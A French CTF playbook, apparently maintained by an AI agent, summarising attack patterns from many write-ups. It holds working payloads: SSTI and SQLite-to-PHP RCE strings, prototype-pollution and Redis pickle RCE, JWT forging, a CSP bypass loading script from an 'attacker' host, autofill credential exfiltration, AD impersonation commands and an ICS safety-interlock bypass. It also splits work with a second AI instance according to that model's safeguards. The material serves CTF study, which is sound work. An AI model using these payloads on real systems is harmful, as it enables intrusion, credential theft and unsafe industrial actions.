# Playbook CTF — patterns réutilisables

Sources : HackerLab Benin 2026 (37 write-ups, `/tmp/opencode/hackerlab-benin-wu/`) et EcowasCTF 2026 (Medium, keizen) ; HITCON 2022 (maple3142), 2023 (wxrdnx), 2024 Quals Seccomp Hell (mephi42), 2025 (splitline) ; php2shell easy/hard ; Hacking-Social_Media-Accounts (DevVj-1, théorique) ; K17 CTF 2025/2026 et DeadSec CTF 2025 (write-ups Discord, Notion, Medium, GitHub) ; index HTB momenbasel intégral (tous les index, 1319 write-ups, `references/momenbasel-full-corpus.md`) ; CyLab Academy (521 write-ups, `references/cylab-academy-writeups.md`) ; veille web 2026 — K17 CTF 2026 (yocchin, kore.one, ctf42), BreizhCTF 2026 / 404CTF 2026 (7h30th3r0n3), DeadSec CTF 2025 (Warriii, baozongwi), FCSC 2026 (breaching), Midnight Flag CTF 2026 (hax1ng), EcowasCTF 2026 (ALLAKORI) et `attack-paths.md` momenbasel. Ne jamais copier les flags : les valeurs sont souvent propres à l'instance. Corpus 2026 élargi : voir section en fin de fichier et les 5 fichiers `references/*-writeups*.md` / `references/*-collection*.md`. Fortresses HTB Synacktiv puis AWS : `references/htb-fortresses.md` (chaînes complètes, état API, patterns ARPT). Complément du 28/11/2026 : `references/ctf-skills-additions.md` (patterns Pwn/Reverse/Web/Crypto/Forensics/IA tirés de `ljagiello/ctf-skills`, MIT, reformulés sans aucun flag ni secret).

## Ouverture T‑0 (vitesse first blood)

- Watcher `~/ctf/arpt_watch.py` : polling 3 s, télécharge automatiquement les fichiers de chaque nouveau challenge dans `/tmp/opencode/arpt/<id>/`, logue énoncé + connection_info, et soumet dès que possible le flag de bienvenue `GN{je_respecte_le_fair_play}` extrait de `/rules` au challenge misc/bienvenue. Ne jamais afficher les identifiants.
- Dès le log `NEW` : lire le log, puis `show <id>` / fichiers déjà locaux, résoudre et soumettre sans attendre de tri par compteur.
- Répartition avec une seconde instance Claude Code locale (ses garde-fous le font bâcher les défis faciles) : Claude Code = web simple/misc/OSINT/crypto légère ; opencode = reverse/pwn/forensics/crypto lourde. Claims dans `/tmp/opencode/arpt/claims.tsv`, consignes dans `/tmp/opencode/arpt/HANDOFF-claude-code.md`.

## Tri rapide

| Signal | Réflexe |
|---|---|
| String suspecte, `.env`, fichier inattendu | LFI / lecture de fichier, double URL-encoding `%252e%252e%252f` |
| `U2FsdGVkX19` | OpenSSL `Salted__` → chercher la passphrase ailleurs (pcap, metadata, endpoint) |
| `==` au début d'une chaîne | chaîne inversée, faire `[::-1]` avant base64 |
| Plusieurs couches d'encodage | base64 → base85 → hex → base32 → reverse → base64, boucler jusqu'à texte lisible |
| Lettres répétitives type `G...H...G...H` par blocs de 5 caractères | Base85/ASCII85 (bloc 5 chars = 4 octets) plutôt que base64 |
| Base32 qui décode en charabia avec `=` en tête au lieu de la fin | chaîne inversée avant decode : `[::-1]` puis `base64.b32decode` |
| Morse (`-`/`.`/espace/`/`) | table standard, `/` = séparateur de mots |
| Rotation alphabet étendue avec ponctuation incluse | ROT47 (pas ROT13) : décale sur tout l'intervalle ASCII imprimable 33-126 |
| `ls -F` affiche un `*` après un nom de fichier | fichier EXÉCUTABLE : lancer `./fichier` plutôt que `cat fichier` |
| Flag format connu + texte décalé | César : calculer le shift sur le préfixe connu |
| Hex dans cookie / commentaire ZIP / grand entier | décoder, puis tester l'endroit attendu (query param, metadata, ASCII) |
| Serveur Flask/Werkzeug, body vide | chercher une route thématique absente des wordlists (`portal`, `delegate`, `diplomat`) |
| Contrôle d'accès web | `X-Forwarded-For: 127.0.0.1`, `Accept-Language`, `rc_redirect`, `redirect_to`, `next` |
| Import XML / fichier métier | XXE entité `file://`, renvoyée dans un champ ; `/proc/self/cmdline` pour les chemins |
| Service ICS / Modbus | lire la carte des registres dans la doc, écrire les coils de verrou |
| Binaire with symbols parlants | `strings`, `objdump -t`, fonctions orphelines = voie intentionnelle |
| pcap | ARP non sollicités = spoofing ;User-Agent atypique noyé dans du bruit = covert channel |
| PHP `memory_limit` ≪ `post_max_size` + session upload progress | race LFI sur `/tmp/sess_<id>` avant cleanup |
| Service seccomp, énoncé « kernel/library-agnostic » | chercher syscall exotique autorisée (ex. `modify_ldt`) ou faille d'implé, pas un syscall classique |
| Message barré Discord fait de `9e`/`9f` | Unicode U+009E/U+009F : `0x9e`→0, `0x9f`→1, grouper par 8 bits → ASCII |
| Chaîne sur 2 caractères Unicode exotiques | mapper les 2 symboles → 0/1, tester les deux ordres |
| Labels DNS fragmentés finissant par un nom de fichier | concaténer les labels, b64decode, IV = 16 premiers octets |
| `Response time` affiché par un formulaire | oracle de préfixe par timing (~100 ms par bon caractère) |
| Magic d'en-tête effacé / pointeur de section hors fichier | restaurer la signature et le pointeur avant toute analyse |
| Binaire qui spin (TLE) au lieu de répondre | ne pas l'exécuter : parser le tableau d'instructions statiquement |
| Clé JSON `json:"-,"` ou clés dupliquées avec casse/Unicode | parser differential Go : dernier gagne, `-` littéral, folding `ſ`/`K` |

## Web

- **LFI → .env → JWT → SSRF (Cagliostro)** : filtre `../` contourné par double encodage, lire `.env`, forger un HS256 `role=admin`, puis `<link rel=attachment href="http://127.0.0.1:8080/flag">` injecté via `|safe` dans WeasyPrint. Le flag peut finir par `}}` (artefact template).
- **SSTI Jinja2** : tester `/endpoint?title={{7*7}}`. RCE : `{{request.application.__globals__.__builtins__.__import__('os').popen('cat /flags/user.txt').read()}}`.
- **SSRF** : IP décimale `2130706433` = `127.0.0.1`, préfixe de token non lié au HMAC (`TRK.` → `PRT.`), import `source_url` arbitraire.
- **Reset password empoisonné** : paramètre `rc_redirect` / `redirect_to` / `return_url` / `next` qui remplace la base de l'URL envoyée par mail. Un bot interne clique le lien : regrouper les commandes en une seule requête shell, les agents successifs s'invalident mutuellement.
- **Headers** : `X-Forwarded-For: 127.0.0.1` + `Accept-Language: en-US` sur une route cachée.
- **Cookies** : valeur hex du `Set-Cookie` → décoder en ASCII → la passer en **query parameter**, pas en cookie ni en header.
- **ActiveMQ OpenWire (CVE-2023-46604)** : ports 61616/61613/61614, module Metasploit avec `ForceExploit true`; une erreur de longueur de réponse n'empêche pas toujours la session.
- **Cloud IAM** : `UpdateAssumeRolePolicy` + `Principal: {"AWS":"*"}` survit à un sweep IR.
- **Flags rotatifs (A/D)** : soumettre immédiatement, ne pas stocker pour plus tard.
- **PHP native primitive (php2shell)** : lire `docker/php.ini` avant tout payload (`diff -u easy/ hard/`) ; corps multipart > `memory_limit` avec `PHP_SESSION_UPLOAD_PROGRESS` et ID contrôlé + `/tmp` tmpfs → race sur `/tmp/sess_<id>`. Viser une primitive native prouvable (`rce_proven`), pas un webshell ni un DoS. `display_startup_errors=On` sert d'oracle ; prévoir prefork 1 worker / `KeepAlive Off`. Status sur serveur séparé : `curl -s <status>/status.php`, polling ~30× `sleep 1`. Tester `?worker=` / `?session=` pour rediriger `/key` et `/check` ; seuls `http`/`https` passent le filtre `parse_url`. Attention : noms de champs et limites différents entre easy et hard.

## Crypto

- **César** : `shift = (ord(chiffre[0]) - ord(prefixe[0])) % 26`, décaler en conservant la casse.
- **ROT13**, **XOR 1 octet** (boucler 256 clés, garder le résultat 100 % imprimable), **AES-128-ECB** avec clé = nom du symbole complété par des `\x00`.
- **Grand entier décimal** → `hex(n)[2:]` → `bytes.fromhex` → ASCII.
- **Legendre / résidus quadratiques** : bit 0 = `r² mod p`, bit 1 = `g·r² mod p` ; `legendre_symbol(c,p) == 1` → 0, sinon 1 ; regrouper 8 bits.
- **ECDSA nonces LCG** : `k_i = H_i·s_i⁻¹ + r_i·s_i⁻¹·d`. Éliminer alpha via `(k3-k2)² = (k2-k1)(k4-k3)` → équation quadratique en `d` → Tonelli-Shanks → vérifier `d·G = Q` → AES-CBC.
- **OTP addition digit-wise** sans retenue : résoudre la clé position par position depuis 2 paires connues, `code[i] = (challenge[i] + key[i]) % 10`.
- **AES clés récupérées** : `pg_read_file` via Postgres superuser colocalisé ; serial device ASCII = clé AES-256 ; blob = `IV(16) || CT` ; `openssl -pbkdf2 -pass pass:...` ; `openssl -nopad` sur un fichier entier.
- **Feistel custom + AES-KW (RFC 3394)** : lire les symboles non appelés dans le binaire, dériver la KEK, dérouler le ciphertext, décompresser gzip/tar.
- **DH maison** : `#public_a` imprime en fait la clé privée ; calculer `master_key = pow(pub_b, priv_a, P)` — peut valoir 1 et tout devenir trivial.
- **Attention aux leurres** : plusieurs chemins déchiffrables, mais seuls ceux contenant le bon format de flag comptent ; un indice dissolution peut pointer vers le bon symbole.
- **Chiffrement maison "addition modulo 256" avec clé dérivée par hash en chaîne** : si un chiffrement par blocs dérive la clé du bloc N+1 via `sha256(bloc_chiffré_N + bloc_clair_N)`, et que le TOUT PREMIER bloc clair est connu/prévisible (ex. un préfixe de commande fixe), on peut retrouver `clé_bloc_1 = (chiffré - clair) mod 256` octet par octet, puis dériver en cascade toutes les clés suivantes sans jamais connaître le secret initial — fonctionne dès qu'un seul bloc de clair est deviné.
- **AES-CBC bit flipping** : en CBC, `P_i = D_k(C_i) XOR C_{i-1}` — modifier un octet du bloc chiffré PRÉCÉDENT modifie le même octet du bloc clair SUIVANT de façon totalement prévisible (XOR avec le delta désiré), sans connaître la clé, au prix de rendre le bloc précédent illisible. Utile pour changer un champ comme `role=user`→`role=admin` dans un cookie/token chiffré dont on connaît le format : calculer l'offset du caractère à changer, XOR le bloc chiffré précédent correspondant avec `ord(actuel) ^ ord(voulu)`.
- **Padding oracle attack (CBC + PKCS7)** : si le serveur distingue un padding invalide (erreur 500) d'un padding valide (page normale) sans vérifier l'intégrité du contenu, on peut déchiffrer N'IMPORTE QUEL ciphertext CBC octet par octet SANS la clé : faire varier le dernier octet du bloc précédent (0x00-0xFF) jusqu'à obtenir un padding valide (`\x01`), en déduire la valeur intermédiaire puis le clair par XOR, puis forcer un padding `\x02\x02`, `\x03\x03\x03`... pour remonter tout le bloc. Si l'IV est fourni avec le ciphertext (ex. dans un cookie), cette primitive de déchiffrement devient aussi une primitive de CHIFFREMENT arbitraire (forger un cookie admin en remontant bloc par bloc depuis la fin).
- **SPF/DMARC en TXT DNS comme canal d'info caché** : `dig domaine.tld TXT` pour SPF, et `dig _dmarc.domaine.tld TXT` pour DMARC (sous-domaine `_dmarc` obligatoire) — ces enregistrements publics peuvent contenir des fragments de flag OSINT, et leur politique laxiste (`?all`, `p=none`) explique aussi pourquoi un domaine est vulnérable au phishing par usurpation d'expéditeur.
- **Multi-symboles avec leurres entièrement fonctionnels** : un challenge à plusieurs items (symboles/scrolls/fragments) peut avoir plusieurs chiffrements qui décodent TOUS parfaitement en texte lisible mais sans format de flag valide — ce sont des rabbit holes volontaires, pas des échecs de script. Le bon chemin est souvent indiqué par un hint textuel embarqué dans un des leurres décodés (ex. "Try the heart" pointant vers un autre symbole). Clé AES/bloc = souvent le NOM de l'item lui-même, complété par des octets nuls à la taille de bloc (`b"nom" + b"\x00"*(16-len("nom"))`).

## Stegano / forensics

- **SNOW / whitespace** : `stegsnow -C fichier.txt` → chaîne `Salted__` → OpenSSL AES avec passphrase trouvée dans le pcap (requête HTTP atypique : `GET /api?debug=ghostkey`, User-Agent curl isolé parmi 500 scans Mozilla).
- **ARP spoofing** : parser le pcap à la main, chercher les `op=2` non sollicités qui revendiquent la gateway, compter les occurrences pour trouver l'attaquant.
- **LSB stéganographie sur RTP/VoIP (G.711)** : si un pcap contient de nombreux paquets RTP quasi identiques, comparer tous les payloads à un paquet "template" majoritaire (XOR octet par octet). Les paquets divergents portent le message caché, souvent 1 bit par octet à une position fixe (ex. offsets pairs uniquement, différence binaire `0x01`/`0x00`). Regrouper les bits (MSB en premier) en octets puis décoder. Scapy (`rdpcap`, couches `UDP`/`RTP`) permet ce traitement directement en Python. Piège : des faux positifs en clair (ex. `flag{` visible dans certains payloads) peuvent être des leurres — le vrai message est souvent encodé (ex. en base64) pas en clair.
- **PNG avec archive ZIP ajoutée après `IEND`** : `binwalk fichier.png` détecte une archive concaténée après la fin du PNG — l'extraire (`binwalk -e` ou `unzip`) peut révéler des centaines de petits fichiers PNG. Si les outils de stego pixel classiques (zsteg, stegsolve, LSB sur les pixels) ne donnent rien, chercher un bit caché dans les MÉTADONNÉES du header plutôt que les pixels : le champ *compression method* du chunk `IHDR` doit valoir 0 par spec PNG — si un lot de fichiers a cette valeur à 0 OU 1 de façon non uniforme, c'est le bit caché (offset fixe = 8 signature + 4 longueur + 4 type + 10 dans les données IHDR = octet 26 du fichier, `octet26 & 1`). Trier les fichiers par nom, regrouper les bits en octets.
- **Steghide bruteforce avec `stegseek`** : si une image résiste à `strings`/`exiftool`/`binwalk`/`foremost`, tenter `stegseek image.jpg /usr/share/wordlists/rockyou.txt` pour bruteforcer le mot de passe steghide directement — sortie en `image.jpg.out`. Toujours vérifier le vrai type de la sortie avec `file` (peut être un `.wav`, pas le format attendu), et chercher un encodage supplémentaire (ROT47, base64...) dans le flux extrait.
- **Métadonnées ZIP** : `zipfile.ZipFile(f).comment` → hex → ASCII ; le vrai secret peut être « sur la cage », pas dedans.
- **PDF blanc sur blanc** : `pdftotext -layout`, fichier anormalement gros, base64 inversé.
- **PDF417** : `pdf417decoder`, pas `zbarimg` ; la carte d'embarquement contient la passphrase OpenSSL.
- **PNG IHDR menteur** : annonce 700×360 mais l'IDAT décompressé contient 470 lignes → patcher la hauteur + CRC, puis lire les lignes cachées. Bits de padding base64/base32 = clé.
- **Firmware custom** : header avec tailles compressée/décompressée, payload XOR bruteforcé sur le magic gzip `1F 8B` (clé 0xA7 dans l'exemple), `gzip.decompress` → TAR → fichiers de config avec token base64.
- **Windows** : SAM via `regipy` (`F[24:32]` = création, `F[8:16]` = dernier logon), EVTX TerminalServices EID 21/22, PSReadLine `ConsoleHost_history.txt`, Prefetch via `pyscca`, USN `$J` avec `reason & 0x200` = suppression, UTC → heure locale.
- **Ransomware custom** : symboles MinGW (`xorshift32`, `xtea_encrypt_block`, `derive_key`), magic custom, seed lisible dans `WinMain`, delta ASCII, CTR `counter=(idx<<32)|counter_low`, écrire `decrypt.py` et traiter tous les `.enc`.
- **Webshell** : double extension `allmatter.php.pdf`, corréler `POST /connexion` + `302 /tableau-de-bord` dans `access.log` pour dater l'intrusion.
- **git** : `git fsck --lost-found`, `git show <commit>:fichier.gpg`, passphrase dans un commentaire de clé SSH ou un `.env` supprimé.
- **OSINT** : extraire IOC (hash, magic, seed, noms de groupes) → plateforme d'intel du challenge → alias. Sur SPA, lire `data.js`/`app.js` et re-fetcher les données randomisées.
- **Exfil DNS + HTA (K17 2025)** : `tshark -Y http` pour trouver `powershell.exe -EncodedCommand`, décoder base64 UTF-16LE → AES-CBC ; labels DNS fragmentés qui finissent par le nom de fichier → concaténer, retirer séparateurs, b64decode, IV = 16 premiers octets, `rstrip(b'\x00')` pour le padding zéros.
- **PRNU pour image matching A/B/query** : empreinte capteur = `img - gaussian_filter(img, sigma)`, normalisation locale de variance `res/(sqrt(local_var)+eps)` plutôt qu'un masque dur (bords = 0,5 % des pixels), soustraire les moyennes ligne/colonne, grid search `sigma=3.5, win=11, eps=0.5`, valider en leave-one-out avant de classifier.
- **Formats graphiques propriétaires** : magic effacé → restaurer la signature et le `fileType` ; pointeur de section hors fichier → réparer avec `struct.pack_into("<i", d, off, val)` ; image GIMP avec filtre tourbillon → réappliquer le même filtre (involutif) ; si `grep` du flag échoue, réparer puis renderer la carte et lire visuellement (dump de tuiles → PNG).
- **OSINT géo** : plaque « NSA Site Number » → registre RF public, popup carte → lat/lon à 3 décimales ; dates + ville dans un fond d'écran → corréler agenda/conférence et lieu secondaire ; légende de tunnel/campus → retrouver plan/parcours, prendre le point élargi puis arrondir.

## Pwn / AD

- **Troncature 16 bits** : `cmp dx, credits` au lieu de `cmp eax` → `qty` tel que `qty*prix & 0xffff` passe le seuil.
- **NUL OOB** : `pin[len] = 0` écrit hors buffer et écrase une guard adjacente ; un hash calculé mais jamais comparé accepte n'importe quoi.
- **S4U (constrained delegation)** : `msDS-AllowedToDelegateTo: cifs/FS01`, UAC `TRUSTED_TO_AUTH_FOR_DELEGATION` → `getTGT.py` / `getST.py -impersonate Administrator` → ccache → `smbclient -k`.
- **RBCD via MAQ** : `addcomputer.py EVIL01$` → `rbcd.py -action write msDS-AllowedToActOnBehalfOfOtherIdentity` → `getST.py -spn cifs/... -impersonate Administrator`.
- **SMB** : `ACCESS_DENIED` = le partage existe ; `BAD_NETWORK_NAME` = inexistant. Tenter en direct le nom suggéré par l'énoncé, y compris `browseable = no`.

## SCADA / ICS (Modbus TCP)

- Carte des registres typique : coils R/W pour vannes/portes/verrous, holding registers (HR) pour niveaux/rapports ASCII, input registers (IR) pour capteurs read-only.
- Bypass d'un interlock de sécurité : désactiver le coil `INTERLOCK` avant l'action physiquement dangereuse (`write_coil(n, False)`), agir sur l'actionneur, puis lire le rapport d'incident texte dans les HR hauts (souvent 2 octets ASCII/registre, longueur dans un HR dédié juste avant).
- Config exportée sans authentification souvent présente (`/api/diag/export`) : le mot de passe peut y être chiffré AES-CBC avec le **serial du device** comme clé (longueur serial = taille clé).
- `pymodbus.client.ModbusTcpClient` : `read_holding_registers`, `write_coil`, assembler les registres en bytes avec `r.to_bytes(2,"big")`.

## AD avancé (S4U / RBCD / shares cachés)

- **S4U2Self + S4U2Proxy (constrained delegation)** : chercher `msDS-AllowedToDelegateTo` + UAC `TRUSTED_TO_AUTH_FOR_DELEGATION` (0x1010200) via `ldapsearch`/BloodHound sur un compte de service. Avec son hash NTLM : `getST.py -spn <service>/<cible> -impersonate Administrator -hashes :<NT> <DOMAIN>/<svc_account>` → ticket exporté en `.ccache` → `export KRB5CCNAME=...` → `smbclient.py -k -no-pass`.
- **RBCD (Resource-Based Constrained Delegation) via MachineAccountQuota** : avec un compte ayant `GenericWrite`/`WriteDACL` sur une cible, créer une machine (`addcomputer.py -computer-name 'EVIL01$' ...`), écrire `msDS-AllowedToActOnBehalfOfOtherIdentity` (`rbcd.py -f 'EVIL01$' -t 'CIBLE$' -action write`), puis `getST.py -spn <service>/<cible> -impersonate Administrator 'DOMAIN/EVIL01$:pass'`. MAQ par défaut = 10, accessible à tout utilisateur standard.
- **Shares SMB cachés** : `ACCESS_DENIED` = le share existe mais droits insuffisants ; `BAD_NETWORK_NAME` = inexistant. Un share `browseable=no` n'apparaît dans aucun listing (`smbclient -L`, `net share`) mais répond à une connexion directe sur son nom exact — toujours tenter le nom suggéré par l'énoncé/un hint en direct.
- Des credentials de service exposés dans un fichier de config applicatif (`ad-connector.properties`, broker ActiveMQ) donnent souvent le pivot initial vers l'AD.

## Web (compléments)

- **SPA tout-JS avec données en clair** : `curl` directement `data.js`/`app.js` ; les réponses aux quiz/puzzles sont parfois codées en dur côté client et validées via `POST /api/check` puis récupération du flag via `POST /api/submit` au-delà d'un seuil de points. Certaines valeurs (IDs, horaires, numéros) sont randomisées par session : toujours re-fetch sur l'instance active, ne jamais réutiliser un write-up tel quel.
- **PJL imprimante réseau (port 9100)** : `@PJL FSDIRLIST NAME="0:/saveDevice/SavedJobs/..."` puis `@PJL FSUPLOAD NAME="..." OFFSET=0 SIZE=N` pour lire un job imprimé sans authentification — souvent accessible seulement depuis l'intérieur du réseau docker, pas depuis l'extérieur.
- **API vault/documents avec statut "deleted"** : un contenu marqué supprimé peut encore être retourné par l'API à un rôle admin, pointant vers une "copie physique" ailleurs (imprimante, backup) — suivre la piste même si le contenu renvoyé semble être une impasse.
- **Honeypots/leurres de flags** : une page admin ou un tableau de bord peut afficher un flag d'un AUTRE challenge/étape en clair pour détourner l'attention. Toujours vérifier le préfixe/format attendu pour la question posée avant de soumettre.
- Quand plusieurs agents/process tournent en parallèle sur le même compte compromis (ex. reset de mot de passe), ils peuvent s'invalider mutuellement : regrouper toute la chaîne post-ATO en une seule requête shell/script juste après l'accès.

## Forensics (compléments Windows / git / stégano avancée)

- **PDF417** (carte d'embarquement, billet) : utiliser `pdf417decoder` (PIL + `PDF417Decoder(im).decode()`), pas `zbarimg` qui ne le supporte pas. Le flux décodé peut cacher une clé/passphrase à la fin d'un champ apparemment anodin.
- **OpenSSL passphrase vs clé brute** : une chaîne hex récupérée (clé USB, QR, PDF417) peut servir de **passphrase** (`openssl enc ... -pbkdf2 -pass pass:<hex>`) plutôt que de clé brute (`-K`) — tester les deux si le déchiffrement échoue silencieusement.
- **Angecryption / PNG multi-étages** : un PNG peut être un fichier chiffré en entier (AES-CBC `-nopad`, taille multiple de 16) qui redonne un AUTRE PNG en sortie. Si l'IHDR annoncé ment sur la hauteur réelle (plus de lignes dans l'IDAT décompressé que la hauteur déclarée), patcher IHDR + recalculer le CRC pour révéler les lignes cachées. Chaîner plusieurs étages (PNG→PNG→PDF) est un pattern complet, pas une impasse après le premier déchiffrement.
- **Bits de padding base64 imbriqués** : une fragment `XX==` en base64 a des bits de padding non utilisés dans le 2e caractère ; les récupérer bit à bit peut révéler un flux encodé une seconde fois (ex. Base32), avec le même principe de padding réutilisé en cascade.
- **git fsck --lost-found** : récupère tous les commits dangling (branche supprimée) d'un dépôt. Un `.env` supprimé dans un ancien commit reste lisible via `git show <commit>:<fichier>` tant que `git gc` n'a pas purgé — chercher aussi un second commit pendant qui ajoute un fichier chiffré utilisant le secret du premier.
- **USN Journal ($Extend\$J)** : parser à la main pour retrouver un `FILE_DELETE` (`reason & 0x200`) précis par nom de fichier ; plusieurs suppressions successives du même fichier existent souvent (nettoyage attaquant vs écrasement ransomware) — prendre la bonne occurrence selon le contexte temporel de la question.
- **SAM via regipy** : champ `F` d'une clé utilisateur → `F[8:16]` = last logon, `F[24:32]` = password last set (= date de création si jamais changé depuis).
- **TerminalServices-LocalSessionManager EVTX** : EID 21/22 = ouverture de session RDP/locale — le PREMIER EID 21 pour un compte donné est la première connexion, pas le dernier `last_logon` du SAM.
- **Prefetch via pyscca** : `f.get_last_run_time(0)` donne l'horodatage précis de la dernière exécution d'un exécutable — fiable pour dater une commande exécutée une seule fois (ex. `mysqldump.exe`).
- **PSReadLine `ConsoleHost_history.txt`** : historique complet des commandes PowerShell tapées, souvent LA source qui révèle toute une chaîne d'attaque/exfiltration en clair.
- **Double déchiffrement en masse** : quand une clé maître est retrouvée (reverse d'un ransomware custom), l'appliquer en boucle sur TOUS les fichiers `.enc` d'un coup (`for f in *.enc; do decrypt.py "$f"; done`) plutôt que cibler un seul fichier — le fichier intéressant se repère souvent par une taille anormale par rapport aux autres.
- **AES-GCM + AAD custom par salon/canal** : si un contexte applicatif inclut channel_id/author dans l'AAD, bien reconstruire l'AAD exact (`f"relay:message:{cid}:{author}"`) sinon `InvalidTag`.
- **Reverse de ransomware custom (xorshift32 / clé obfusquée)** : chercher les symboles MinGW parlants (`xorshift32`, `derive_key`, `OBFUSCATED_KEY`), rejouer le PRNG en Python à l'identique pour dériver la clé statiquement sans tourner le binaire — attention aux deltas/constantes non-standard dans un XTEA/Feistel maison (lire l'asm, pas supposer l'algo standard).

## SQLi → RCE (SQLite VACUUM INTO)

- **SQLite `VACUUM INTO` comme primitive d'écriture de fichier arbitraire** : si une injection SQL permet d'exécuter des requêtes arbitraires sur une base SQLite accessible en écriture au répertoire web, `VACUUM INTO 'chemin.php'` dump toute la base courante dans un nouveau fichier à l'emplacement choisi. Si un champ de la base contient du code PHP (ex. une valeur précédemment insérée via un paramètre stocké), le fichier dumpé devient un fichier PHP exécutable.
- Payload type (via un paramètre `msg` injecté, ex. `?msg=<?=\`id\`` enregistré d'abord, puis l'injection SQL) :
  ```
  ?msg=<?=`id`';VACUUM INTO 'a.php';
  ```
  `<?=\`id\`` est du PHP valide (short echo tag) qui exécute `id` en shell et affiche la sortie. La requête injectée clôture la chaîne SQL (`'`) puis exécute `VACUUM INTO 'a.php'` pour dumper la base (contenant le payload PHP stocké) dans un fichier accessible via le webroot.
- **Chaîner pour un shell complet** : écrire plusieurs fichiers dont les NOMS sont des commandes shell courtes (ex. un fichier nommé `zip`), puis déclencher l'exécution de ces noms de fichiers comme commandes via un pipe généré par le PHP RCE initial (ex. équivalent de `ls|sh` mais en plus court) — le nom de fichier devient littéralement la commande exécutée.
- Le chemin de sortie du fichier dumpé est souvent prévisible/dérivable (ex. basé sur l'IP du client) : si `VACUUM INTO` réussit sans retour direct, deviner/calculer le chemin plutôt que chercher un retour explicite.

## Web avancé (HTB challenges — Prototype Pollution / JWT / SSRF / Type Juggling)

- **Prototype Pollution → injection d'AST dans un moteur de template (Pug/similaire)** : si une fonction type `unflatten`/`flat` transforme des clés pointées (`"a.b.c": val`) en objets imbriqués sans filtrer `__proto__`, polluer `Object.prototype` via une clé `__proto__.xxx` dans le JSON envoyé. Si le moteur de template compile en AST et qu'un attribut comme `block` est lisible depuis le prototype pollué, injecter un nœud `{"type":"Text","val":"..."}` affiche du texte arbitraire ; si le moteur utilise un attribut type `line` pour générer du code de debug, injecter du JS dans ce champ peut donner du RCE direct (`process.mainModule.require("child_process").execSync(...)`). Toujours vérifier les conditions de validation préalables (ex. un champ `name` qui doit `includes()` une valeur précise) qui doivent être satisfaites dans la même requête.
- **HTTP Parameter Pollution (HPP) entre reverse-proxy et backend** : si un frontend (ex. Flask/Werkzeug) et un backend (ex. Node/Express) ne parsent pas les paramètres dupliqués de la même façon (le premier ne garde que la 1re occurrence, l'autre les combine/garde la dernière), envoyer le MÊME paramètre deux fois dans une requête sensible (ex. `amount=10&amount=99999`) peut faire que la validation côté front voit une valeur alors que le traitement réel côté back en utilise une autre — classique sur des endpoits financiers (retrait, montant, quantité).
- **PHP type juggling combiné (comparaison stricte puis faible)** : un contrôle d'accès en `===` peut être contourné en amont (en évitant simplement la valeur sensible attendue), puis un `switch($val) { case 'texte': ... }` qui compare en interne avec `==` accepte `true` comme équivalent de n'importe quelle chaîne non vide — envoyer `{"type": true}` (booléen JSON, pas la chaîne `"true"`) peut à la fois passer un contrôle strict ET matcher un `case` sur `==`.
- **SSRF via Gopher vers Redis → RCE par désérialisation** : si un service interne (ex. worker Python) lit des jobs depuis Redis et les désérialise (`pickle.loads`), et qu'une SSRF permet de choisir une URL arbitraire suivie par le serveur (`FOLLOWLOCATION`), utiliser `gopher://127.0.0.1:6379/_<commande Redis URL-encodée>` (le `_` juste après `/` est le marqueur Gopher, pas transmis à Redis) pour injecter directement une commande `HSET`/`SET` dans Redis sans accès réseau direct au port 6379. Construire le payload pickle avec `__reduce__` retournant `(exec, ("payload python",))`, l'encoder en base64 si le consommateur fait un `b64decode` avant `pickle.loads`.
- **JWT `alg: none` avec comparaison sensible à la casse** : si le code vérifie `alg == 'none'` (en minuscule exact) pour rejeter les tokens non signés, essayer `"NONE"`/`"None"`/variantes de casse — certaines librairies JWT côté vérification traitent toute valeur différente de la chaîne exacte comme "pas none" et tombent dans une branche qui accepte quand même une signature vide. Pour FORGER un tel token quand la librairie cliente refuse d'émettre `alg:none`, construire le JWT à la main (base64 de l'en-tête + payload, signature vide, strip des `=` de padding) plutôt que de passer par l'API de la lib.
- **SSTI différée via un champ utilisateur stocké** : si une route admin affiche une liste de noms d'utilisateurs en les passant directement à un moteur de template (JsRender, Jinja, etc.) au lieu de les échapper, s'inscrire avec un payload SSTI comme NOM D'UTILISATEUR, puis accéder (via JWT forgé ou autre bypass) à la page admin qui déclenche le rendu — le payload s'exécute au moment où l'admin (ou nous via bypass) consulte la liste, pas à l'inscription.

## Web avancé (JS / bundler / CSP)

- **"Poor man's bundler" → pollution globale par ASI** : si plusieurs fichiers JS sont concaténés tels quels (`fs.readFileSync` + `+ '\n'`) sans vérifier que chacun termine par `;`, l'Automatic Semicolon Insertion de JS peut faire que la valeur de retour d'un fichier (ex. une classe/fonction définie en dernière ligne sans point-virgule) soit directement APPELÉE ou assignée à une variable globale du fichier suivant. Repérer ce pattern : chercher le fichier qui ne finit pas par `;` dans un bundle concaténé.
- **`this` incorrect dans une méthode de prototype composée** : `fputils.compose(fnA, fnB, obj.methode)` perd le binding `this` de `obj` — la méthode s'exécute avec `this === window/globalThis`. Si la méthode lit des propriétés par défaut sur `this` (`this.algo ||= 'AES-GCM'`), ces valeurs deviennent contrôlables via des globales (`window.name`, etc.) si elles n'ont jamais été fixées ailleurs.
- **Bypass JSONP/callback via `delete`** : si un endpoint JSONP filtre le nom de callback avec une regex type `/[^\[\]\w$.]/g` (seulement alphanumérique, `$`, `[`, `]`, `.`), un payload `delete[objetGlobal][0].proprieteATruquer` reste une expression JS valide exécutée comme "callback" et permet de désactiver une protection (ex. `DOMPurify.isSupported`) sans injecter de script direct.
- **CSP bypass via réutilisation d'un nonce de script dynamique** : si la page recharge un `<script src=... nonce=...>` depuis un gestionnaire global accessible (`window.onload`, etc.) et que ce gestionnaire est appelable depuis une autre fenêtre (`opener.onload()`), rediriger la source via `<base href="https://attacker/">` injecté au préalable fait charger le script malveillant SANS violer la CSP (le nonce est repris par la recharge du handler légitime).
- **Fuite via chaîne de fenêtres `window.open`** : `attacker → w1 → w2`, avec `w2` manipulant `opener.opener` pour agir sur `w1` depuis l'extérieur (contournement de same-origin partiel via relations opener). `history.back()` sur l'onglet attaquant peut ramener sur une page précédente (ex. le secret visité par un bot) si la navigation s'est faite dans le même tab.

## Web : allowlists, parsers et smuggling

- **Allowlist IP court-circuitée (K17 2025)** : DNS rebinding TTL=1 en round-robin entre IP autorisée et 127.0.0.1 (`dnslib` + serveur UDP/TCP), hostname aléatoire, requêtes parallèles. Si le code valide `parsed.hostname`, tester l'userinfo `https://own/@allowed.host` : le hostname validé n'est pas celui contacté.
- **Exfil par bot Chrome / autofill** : injecter un `<form>` username/password via `.html()` jQuery avec `onchange` → XHR GET de `this.value` ; le gestionnaire de mots de passe remplit et exfiltre dans les logs HTTP (collecteur passif).
